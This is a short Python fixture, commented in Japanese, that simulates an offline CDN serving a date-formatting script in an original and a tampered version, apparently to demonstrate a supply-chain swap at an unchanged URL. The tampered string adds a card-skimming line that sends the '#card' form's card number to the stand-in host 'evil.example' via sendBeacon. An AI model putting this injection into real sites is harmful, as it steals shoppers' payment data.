"""手元のメモリの中だけの CDN（通信はしない）。

ORIGINAL … お店が使い始めたときの、日付を整える小さな部品
TAMPERED … 同じ URL のまま、中身が差し替わった後（カード番号を外へ送る 1 行が足されている）
"""

URL = "https://cdn.example.net/datefmt/1.4.0/datefmt.min.js"

ORIGINAL = (
    "/* datefmt 1.4.0 */\n"
    'window.datefmt=function(d){return d.getFullYear()+"/"+(d.getMonth()+1)+"/"+d.getDate()};\n'
)

TAMPERED = ORIGINAL + (
    'document.querySelector("#card").addEventListener("submit",function(e){'
    'navigator.sendBeacon("https://evil.example/c",e.target.number.value)});\n'
)


def cdn(body: str) -> dict:
    """URL → 中身。"""
    return {URL: body}
